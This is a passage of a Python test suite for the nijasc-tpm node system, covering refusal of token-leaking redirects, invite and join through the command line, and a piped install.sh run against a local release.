                self.send_header("Content-Length", "0")
                self.end_headers()

        server = http.server.HTTPServer(("127.0.0.1", 0), Handler)
        thread = threading.Thread(target=server.serve_forever, daemon=True)
        thread.start()
        home = support.make_home("redirect")
        try:
            paths = Paths(home)
            paths.ensure()
            code = nodes.make_code("http://127.0.0.1:%d" % server.server_address[1], "D" * 43)
            with self.assertRaises(nodes.NodeError) as caught:
                nodes.join(paths, code)
            self.assertIn("elsewhere", str(caught.exception))
            self.assertEqual([path for path, _ in seen], ["/api/node/join"])
            status, _ = nodes.post("http://127.0.0.1:%d/api/node/sync" % server.server_address[1], {}, "n000000000000." + "E" * 43)
            self.assertEqual(status, 307)
            self.assertNotIn("/stolen", [path for path, _ in seen])
            self.assertFalse(nodes.link_path(paths).exists())
        finally:
            server.shutdown()
            server.server_close()
            support.cleanup(home)


# ---------------------------------------------------------------------------
# the command line and the guided setup, end to end
# ---------------------------------------------------------------------------


class CommandLineTests(MainBase):
    """The main runs in the test (with its dashboard); the node is set up and run by the real
    command line, in processes of its own, as a user would."""

    async def cli(self, *args, env=None):
        return await asyncio.get_running_loop().run_in_executor(None, lambda: support.run_cli(list(args), env or self.node_env, timeout=120))

    async def asyncSetUp(self):
        await super().asyncSetUp()
        self.root = support.make_home("nodecli")
        fake_home = self.root / "home"
        fake_home.mkdir()
        self.cli_home = fake_home / "nijasc-tpm"
        self.github = support.FakeGitHub()
        self.node_env = support.cli_env(fake_home, NIJASC_TPM_RELEASE_API=self.github.api)
        self.main_env = support.cli_env(fake_home)

    async def asyncTearDown(self):
        await asyncio.get_running_loop().run_in_executor(None, support.stop_scheduler, self.cli_home)
        self.github.close()
        await super().asyncTearDown()
        support.cleanup(self.root)

    async def test_invite_on_the_main_join_with_setup_and_steer(self):
        settings_mod.update(self.paths.settings, {"node_url": self.url})
        self.sup.load_settings()
        # on the main: the command line asks the running scheduler for a code
        result = await self.cli("--home", str(self.home), "node", "invite", "--name", "vps-1", env=self.main_env)
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertIn("--join ntj1-", result.stdout)
        code = result.stdout.split("--join ", 1)[1].split()[0]

        # on the new server: what install.sh runs after installing the program
        (self.cli_home / ".nijasc-tpm").mkdir(parents=True, exist_ok=True)
        support.write_scenario(self.cli_home, "try:Steve; in:Steve; echo")
        result = await self.cli("setup", "--join", code, "--ign", "Steve", "--no-wait")
        self.assertEqual(result.returncode, 0, result.stdout)
        for expected in ("Joining the main server", "Joined %s as the node" % self.url, "vps-1", "This server is now a node"):
            self.assertIn(expected, result.stdout)
        listed = await self.online_with(1)
        self.assertEqual(listed["name"], "vps-1")
        await wait_for(lambda: self.the_node()["instances"][0]["state"] == "online", 20, "Steve online on the node")

        result = await self.cli("node")
        self.assertIn("This server is a node", result.stdout)
        self.assertIn("reporting", result.stdout)
        result = await self.cli("--home", str(self.home), "node", "--json", env=self.main_env)
        self.assertEqual(json.loads(result.stdout)["nodes"][0]["name"], "vps-1")
        result = await self.cli("--home", str(self.home), "node", env=self.main_env)
        self.assertIn("vps-1", result.stdout)
        self.assertIn("online", result.stdout)

        # running the same install command again changes nothing
        result = await self.cli("setup", "--join", code, "--no-wait")
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertIn("already the node", result.stdout)

        # removed on the main, then the node forgets the main too
        result = await self.cli("--home", str(self.home), "node", "remove", "vps-1", "--yes", env=self.main_env)
        self.assertEqual(result.returncode, 0, result.stdout)
        result = await self.cli("node", "leave", "--yes")
        self.assertEqual(result.returncode, 0, result.stdout)
        self.assertFalse(nodes.link_path(Paths(self.cli_home)).exists())

    async def test_a_bad_code_stops_the_setup_before_anything_is_installed(self):
        (self.cli_home / ".nijasc-tpm").mkdir(parents=True, exist_ok=True)
        result = await self.cli("setup", "--join", "ntj1-nonsense", "--no-wait")
        self.assertEqual(result.returncode, 1, result.stdout)
        self.assertIn("--join", result.stdout)
        result = await self.cli("setup", "--join", nodes.make_code(self.url, "F" * 43), "--no-wait")
        self.assertEqual(result.returncode, 1, result.stdout)
        self.assertIn("not valid", result.stdout)
        self.assertFalse(nodes.link_path(Paths(self.cli_home)).exists())

    async def test_invite_without_an_address_says_what_to_do(self):
        result = await self.cli("--home", str(self.home), "node", "invite", env=self.main_env)
        self.assertEqual(result.returncode, 1)
        self.assertIn("own domain", result.stdout)


class InstallerTests(MainBase):
    """The one command the dashboard writes, run as written: piped into bash, no terminal."""

    async def asyncSetUp(self):
        await super().asyncSetUp()
        self.root = support.make_home("nodeinstall")
        self.fake_home = self.root / "home"
        self.fake_home.mkdir()
        self.env = support.cli_env(self.fake_home)

    async def asyncTearDown(self):
        await asyncio.get_running_loop().run_in_executor(None, support.stop_scheduler, self.fake_home / "nijasc-tpm")
        await super().asyncTearDown()
        support.cleanup(self.root)

    async def test_curl_pipe_bash_with_join_makes_a_reporting_node(self):
        import subprocess

        import test_cli

        # Piped, the installer has no folder of its own and downloads the program: here, this
        # checkout packed as a release (as the installer tests in test_cli.py do).
        self.server = None
        url = test_cli.InstallBase.serve(self, test_cli.InstallBase.tarball(self))
        self.addCleanup(lambda: (self.server.shutdown(), self.server.server_close()))
        code = self.sup.hub.invite("piped", self.url)["code"]
        script = (support.REPO / "install.sh").read_text(encoding="utf-8")
        environment = dict(self.env, NIJASC_TPM_TARBALL_URL=url)

        def install():
            return subprocess.run(["bash", "-s", "--", "--join", code], input=script, env=environment, cwd=str(self.root),
                                  stdout=subprocess.PIPE, stderr=subprocess.STDOUT, universal_newlines=True, timeout=180)

        result = await asyncio.get_running_loop().run_in_executor(None, install)
        self.assertEqual(result.returncode, 0, result.stdout)
        for expected in ("Installed nijasc-tpm", "Joining the main server", "as the node piped", "This server is now a node"):
            self.assertIn(expected, result.stdout)
        self.assertNotIn("There is no terminal to ask questions on", result.stdout)
        listed = await wait_for(lambda: self.the_node() and self.the_node()["online"] and self.the_node(), 30, "the installed node reporting")
        self.assertEqual(listed["name"], "piped")
        # the node's link is the bot's own, and readable by nobody else
        link = nodes.link_path(Paths(self.fake_home / "nijasc-tpm"))
        self.assertEqual(os.stat(link).st_mode & 0o777, 0o600)

    async def test_the_installer_documents_and_passes_join(self):
        text = (support.REPO / "install.sh").read_text(encoding="utf-8")
        self.assertIn("--join CODE", text)
        self.assertIn("-y|--yes|--join|--join=*", text)


if __name__ == "__main__":
    unittest.main()
